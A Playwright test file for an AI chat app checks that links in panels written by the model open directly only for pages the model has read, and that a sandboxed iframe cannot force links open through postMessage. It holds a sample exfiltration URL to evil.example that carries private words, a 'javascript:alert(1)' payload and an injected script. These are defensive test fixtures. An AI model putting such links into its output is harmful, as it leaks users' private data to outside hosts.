import type { Page } from "@playwright/test";
import { TestClient } from "../fixtures/client.ts";
import type { Script } from "../fixtures/fake-model.ts";
import type { FakeWeb } from "../fixtures/fake-web.ts";
import type { TestServer } from "../fixtures/server.ts";
import { expect, password, send, testWithWeb as test } from "./helpers.ts";

const read = "http://ferry.example/times", evil = "https://evil.example/?d=private%20words";
const item = (page: Page) => page.frameLocator("iframe.item-frame");
const dialog = (page: Page) => page.getByRole("dialog", { name: "Open this link?" });
const make = (type: string, content: string) => ({ name: "panel", args: { action: "create", type, title: "Item", content } });

/** A chat with the web, in which the model does these calls one after the other. */
async function chat(page: Page, server: TestServer, web: FakeWeb): Promise<void> {
  // Tabs that open show a page made here, so that nobody real is asked.
  await page.context().route((url) => url.hostname !== "localhost", (route) => route.fulfill({ contentType: "text/html", body: "<title>elsewhere</title>" }));
  web.site("ferry.example", () => ({ headers: { "content-type": "text/html" }, body: `<html><head><title>Timetable</title></head><body><article><p>${"The harbour ferry sails every hour. ".repeat(20)}</p></article></body></html>` }));
  const ada = new TestClient(server.port);
  await ada.signIn("signin", { username: "ada", password });
  await ada.connect();
  await ada.confirmed("web.saveSettings", { pages: true });
  const { id } = await ada.call("conversations.create", { kind: "chat", web: true });
  await page.goto(`http://localhost:${server.port}/#/c/${id}`);
}
const does = (...calls: ReturnType<typeof make>[]): Script => (request) => {
  const messages = request.messages, from = messages.findLastIndex(({ role }) => role === "user");
  const next = calls[messages.slice(from).filter(({ role }) => role === "tool").length];
  return next ? { calls: [next] } : { text: "Done." };
};
const reads = { name: "read", args: { path: read } } as unknown as ReturnType<typeof make>;
const tabs = (page: Page) => page.context().pages().length;

/** What the click opens shows this address and knows nothing of where it came from. */
async function opens(page: Page, act: () => Promise<void>, address: string): Promise<void> {
  const tab = page.context().waitForEvent("page");
  await act();
  const opened = await tab;
  await opened.waitForURL(address);
  expect([await opened.title(), await opened.evaluate("document.referrer"), await opened.evaluate("window.opener")]).toEqual(["elsewhere", "", null]);
  await opened.close();
}

test("a link of a document opens at once when its page was read, and any other shows its address first", async ({ admin: page, server, script, web }) => {
  await chat(page, server, web);
  script(does(reads, make("markdown", `# Ferries\n\nSee [the timetable](${read}), [the timetable and more](${read}#private), [**another** one](${evil} "a harmless title") and [a letter](mailto:x@evil.example).`)));
  await send(page, `Write down what ${read} says`);
  const link = (name: string) => item(page).getByRole("link", { name, exact: true });
  await expect(link("the timetable")).toBeVisible();
  await expect(page.locator("iframe.item-frame")).toHaveAttribute("sandbox", "allow-scripts");
  await expect(page.getByRole("article", { name: "Assistant" }).getByText("Done.")).toBeVisible();

  await opens(page, () => link("the timetable").click(), read);
  await expect(dialog(page)).toBeHidden();
  await opens(page, async () => { await link("the timetable").focus(); await page.keyboard.press("Enter"); }, read);

  const before = tabs(page);
  await link("the timetable and more").click();
  await expect(dialog(page)).toContainText(`${read}#private`);
  await dialog(page).getByRole("button", { name: "Cancel" }).click();
  await expect(dialog(page)).toBeHidden();
  await item(page).getByText("another").click();
  await expect(dialog(page)).toContainText(evil);
  expect(tabs(page)).toBe(before);
  for (const width of [1280, 390]) for (const colorScheme of ["light", "dark"] as const) {
    await page.setViewportSize({ width, height: 800 });
    await page.emulateMedia({ colorScheme });
    // The item is drawn again in the other colours.
    await expect(item(page).locator("html")).toHaveAttribute("data-theme", colorScheme);
    await expect(page.locator(".item-view").getByText("Opening")).toHaveCount(0);
    // A narrow page draws the panel anew, and with it the question is gone.
    if (!(await dialog(page).isVisible())) await item(page).getByText("another").click();
    await expect(dialog(page)).toBeVisible();
    await page.screenshot({ path: `test-results/panel-links-pictures/link-${width}-${colorScheme}.png`, animations: "disabled" });
  }
  await page.setViewportSize({ width: 1280, height: 800 });
  if (!(await dialog(page).isVisible())) await item(page).getByText("another").click();
  await opens(page, () => dialog(page).getByRole("button", { name: "Open", exact: true }).click(), evil);
  await expect(dialog(page)).toBeHidden();

  // The item is still there, and a letter is not a page.
  await link("a letter").click();
  await expect(link("the timetable")).toBeVisible();
  await expect(dialog(page)).toBeHidden();
  expect(tabs(page)).toBe(before);
});

test("a tab that the browser blocks becomes the question, and nothing the frame says can change what it asks", async ({ admin: page, server, script, web }) => {
  await chat(page, server, web);
  script(does(make("markdown", `See [the timetable](${read}).`), reads));
  await send(page, `Look at ${read}`);
  await expect(page.getByRole("article", { name: "Assistant" }).getByText("Done.")).toBeVisible();
  const link = item(page).getByRole("link", { name: "the timetable" });
  // The page was read after the item was drawn.
  await opens(page, () => link.click(), read);

  await page.evaluate("window.open = () => null");
  await link.click();
  await expect(dialog(page)).toContainText(read);
  const frame = page.frames().find((each) => each !== page.mainFrame());
  for (const address of ["javascript:alert(1)", evil]) await frame?.evaluate((sent) => { (globalThis as unknown as { parent: { postMessage: (data: object, to: string) => void } }).parent.postMessage({ type: "link", address: sent }, "*"); }, address);
  await page.waitForTimeout(300);
  await expect(dialog(page)).toHaveCount(1);
  await expect(dialog(page)).toContainText(read);
  await expect(dialog(page)).not.toContainText("evil.example");
  await expect(link).toBeAttached();
});

test("a page the model wrote is not listened to when it says the same", async ({ admin: page, server, script, web, browserName }) => {
  await chat(page, server, web);
  const content = `<!doctype html><button>Press</button><p id="out"></p><script>
const say = () => { for (const address of ["${read}", "${evil}"]) parent.postMessage({ type: "link", address }, "*"); document.getElementById("out").textContent += "said "; };
say(); document.querySelector("button").onclick = say;
</script>`;
  script(does(reads, make("html", content)));
  await send(page, `Look at ${read}`);
  await expect(page.getByRole("article", { name: "Assistant" }).getByText("Done.")).toBeVisible();
  const before = tabs(page);
  await item(page).getByRole("button", { name: "Press" }).click();
  if (browserName === "chromium") await expect(item(page).locator("#out")).toHaveText("said said");
  await page.waitForTimeout(500);
  await expect(dialog(page)).toHaveCount(0);
  expect(tabs(page)).toBe(before);
  await expect(page.locator("iframe.item-frame")).toHaveAttribute("sandbox", "allow-scripts");
});
